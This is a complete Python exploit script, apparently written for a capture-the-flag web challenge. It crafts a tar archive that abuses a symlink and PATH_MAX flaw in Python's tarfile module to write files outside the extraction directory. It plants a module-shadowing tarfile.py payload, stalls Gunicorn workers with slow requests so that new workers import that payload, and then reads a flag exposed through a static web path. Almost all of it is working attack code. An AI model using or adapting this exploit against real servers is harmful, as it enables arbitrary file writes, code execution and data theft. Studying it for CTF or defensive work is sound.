#!/usr/bin/env python3
import argparse, io, os, socket, ssl, tarfile, threading, time
import posixpath
from urllib.parse import urlparse

# /app/tarfile.py; imported by a newly spawned Gunicorn worker before stdlib tarfile.
# Keep this very small: total HTTP multipart body must be <= 1024 bytes.
STAGE2 = (
    b"import os\n"
    b"os.makedirs('/app/static',exist_ok=True)\n"
    b"open('/app/static/imported','w').write('1')\n"
    b"open('/app/static/ls','w').write('\\n'.join(os.listdir('/')))\n"
    b"for n in os.listdir('/'):\n"
    b" if n.startswith('flag-'):\n"
    b"  p='/app/static/flag'\n"
    b"  try:os.unlink(p)\n"
    b"  except:pass\n"
    b"  os.symlink('/'+n,p)\n"
    b"  break\n"
)

MAX_PATH = 4096
STEPS = "abcdefghijklmnop"
LONG = "l" * 254


def parse_base(url):
    if '://' not in url:
        url = 'http://' + url
    u = urlparse(url)
    if not u.hostname:
        raise SystemExit('bad URL')
    scheme = u.scheme or 'http'
    port = u.port or (443 if scheme == 'https' else 80)
    return scheme, u.hostname, port, u.path.rstrip('/'), u.netloc


def open_sock(scheme, host, port, timeout=12):
    s = socket.create_connection((host, port), timeout=timeout)
    if scheme == 'https':
        s = ssl.create_default_context().wrap_socket(s, server_hostname=host)
    s.settimeout(timeout)
    return s


def read_resp(sock):
    out = bytearray()
    while True:
        try:
            b = sock.recv(4096)
        except socket.timeout:
            break
        if not b:
            break
        out.extend(b)
    return bytes(out)


def first_line(resp):
    h = resp.partition(b'\r\n\r\n')[0]
    return h.splitlines()[0].decode(errors='replace') if h else 'NO RESPONSE'


def build_tar(dest_len=78):
    # /app/uploads/<32hex>/<32hex> length is 78. We need the real symlink-expanded
    # path near PATH_MAX but each path component <=255.
    comp_len = min(254, (MAX_PATH - dest_len) // (len(STEPS) + 1))
    comp = 'd' * comp_len

    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode='w:bz2', format=tarfile.GNU_FORMAT, compresslevel=9) as tar:
        long_path = ''
        short_path = ''

        # Original CVE-2025-4517 layout: long physical directories, short symlink chain.
        for ch in STEPS:
            d = posixpath.join(long_path, comp) if long_path else comp
            ti = tarfile.TarInfo(d); ti.type = tarfile.DIRTYPE; ti.mode = 0o755; tar.addfile(ti)

            s = posixpath.join(long_path, ch) if long_path else ch
            ti = tarfile.TarInfo(s); ti.type = tarfile.SYMTYPE; ti.linkname = comp; ti.mode = 0o777; tar.addfile(ti)

            long_path = d
            short_path = posixpath.join(short_path, ch) if short_path else ch

        # This symlink is beyond PATH_MAX after expansion on vulnerable Python.
        pivot = posixpath.join(short_path, LONG)
        ti = tarfile.TarInfo(pivot); ti.type = tarfile.SYMTYPE
        ti.linkname = '../' * len(STEPS)
        ti.mode = 0o777; tar.addfile(ti)

        # pivot resolves to the extraction root. From /app/uploads/<uid>/<upid>, ../../../ is /app.
        ti = tarfile.TarInfo('escape'); ti.type = tarfile.SYMTYPE
        ti.linkname = pivot + '/../../..'
        ti.mode = 0o777; tar.addfile(ti)

        # If arbitrary write works, this marker is served immediately.
        content = b'w'
        ti = tarfile.TarInfo('escape/static/w'); ti.type = tarfile.REGTYPE
        ti.size = len(content); ti.mode = 0o664; tar.addfile(ti, io.BytesIO(content))

        # Plant module shadowing payload.
        ti = tarfile.TarInfo('escape/tarfile.py'); ti.type = tarfile.REGTYPE
        ti.size = len(STAGE2); ti.mode = 0o664; tar.addfile(ti, io.BytesIO(STAGE2))

    return buf.getvalue()


def multipart_body(tar_data, boundary='x'):
    return (f'--{boundary}\r\n'
            f'Content-Disposition:form-data;name=file;filename=x.tar\r\n\r\n').encode() + tar_data + f'\r\n--{boundary}--'.encode()


def upload(url, body, boundary='x'):
    scheme, host, port, base, netloc = parse_base(url)
    s = open_sock(scheme, host, port, timeout=25)
    req = (f'POST {base}/untar HTTP/1.1\r\n'
           f'Host: {netloc}\r\n'
           f'User-Agent: ctf\r\n'
           f'Content-Type: multipart/form-data; boundary={boundary}\r\n'
           f'Content-Length: {len(body)}\r\n'
           f'Connection: close\r\n\r\n').encode() + body
    s.sendall(req)
    r = read_resp(s); s.close(); return r


def http_get(url, path, timeout=8):
    scheme, host, port, base, netloc = parse_base(url)
    s = open_sock(scheme, host, port, timeout=timeout)
    req = (f'GET {base}{path} HTTP/1.1\r\n'
           f'Host: {netloc}\r\n'
           f'User-Agent: ctf\r\n'
           f'Connection: close\r\n\r\n').encode()
    s.sendall(req)
    r = read_resp(s); s.close()
    h, _, data = r.partition(b'\r\n\r\n')
    st = h.splitlines()[0].decode(errors='replace') if h else 'NO RESPONSE'
    return st, data


def show(url, path):
    st, data = http_get(url, path)
    extra = ''
    if ' 200 ' in st and data:
        extra = ' ' + data[:160].decode(errors='replace')
    print(f'[+] GET {path}: {st}{extra}')
    return st, data


def hang_one(url, seconds, idx):
    scheme, host, port, base, netloc = parse_base(url)
    boundary = f'z{idx}'
    prefix = (f'--{boundary}\r\nContent-Disposition:form-data;name=file;filename=hang.tar\r\n\r\n').encode()
    req = (f'POST {base}/untar HTTP/1.1\r\n'
           f'Host: {netloc}\r\n'
           f'User-Agent: ctf\r\n'
           f'Content-Type: multipart/form-data; boundary={boundary}\r\n'
           f'Content-Length: 1000\r\n'
           f'Connection: keep-alive\r\n\r\n').encode() + prefix + b'A'
    try:
        s = open_sock(scheme, host, port, timeout=10)
        s.sendall(req)
        time.sleep(seconds)
        s.close()
    except Exception as e:
        print(f'[!] hang worker {idx}: {e}')


def hang_workers(url, workers, seconds):
    print(f'[+] hanging {workers} worker request(s) for {seconds}s')
    th = []
    for i in range(workers):
        t = threading.Thread(target=hang_one, args=(url, seconds, i), daemon=True)
        t.start(); th.append(t); time.sleep(0.2)
    for t in th:
        t.join()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('url')
    ap.add_argument('--skip-upload', action='store_true')
    ap.add_argument('--skip-hang', action='store_true')
    ap.add_argument('--workers', type=int, default=8)
    ap.add_argument('--hang', type=int, default=70)
    ap.add_argument('--tries', type=int, default=40)
    args = ap.parse_args()

    if not args.skip_upload:
        tar_data = build_tar()
        body = multipart_body(tar_data)
        print(f'[+] bz2 pathmax tar size  = {len(tar_data)}')
        print(f'[+] multipart body size   = {len(body)}')
        if len(body) > 1024:
            raise SystemExit('[!] body > 1024; abort')
        r = upload(args.url, body)
        print(f'[+] upload /untar => {first_line(r)}')
        msg = r.partition(b'\r\n\r\n')[2]
        if msg:
            print(msg[:300].decode(errors='replace'))
        st, _ = show(args.url, '/static/w')
        if ' 200 ' not in st:
            print('[-] /static/w is 404: arbitrary write did not happen. On python:3.14.5 this usually means the tarfile CVE is patched.')
            print('[-] Do not use --skip-upload until /static/w is 200.')
            return

    if not args.skip_hang:
        hang_workers(args.url, args.workers, args.hang)
        show(args.url, '/static/imported')
        show(args.url, '/static/ls')

    for i in range(args.tries):
        st, data = http_get(args.url, '/static/flag')
        print(f'[+] GET /static/flag try {i+1}/{args.tries}: {st}')
        if ' 200 ' in st and data:
            print(data.decode(errors='replace'))
            return
        time.sleep(2)

    print('[-] flag not ready.')
    print('    If /static/w was 200 but /static/imported was 404, retry with --skip-upload --workers 12 --hang 90.')

if __name__ == '__main__':
    main()
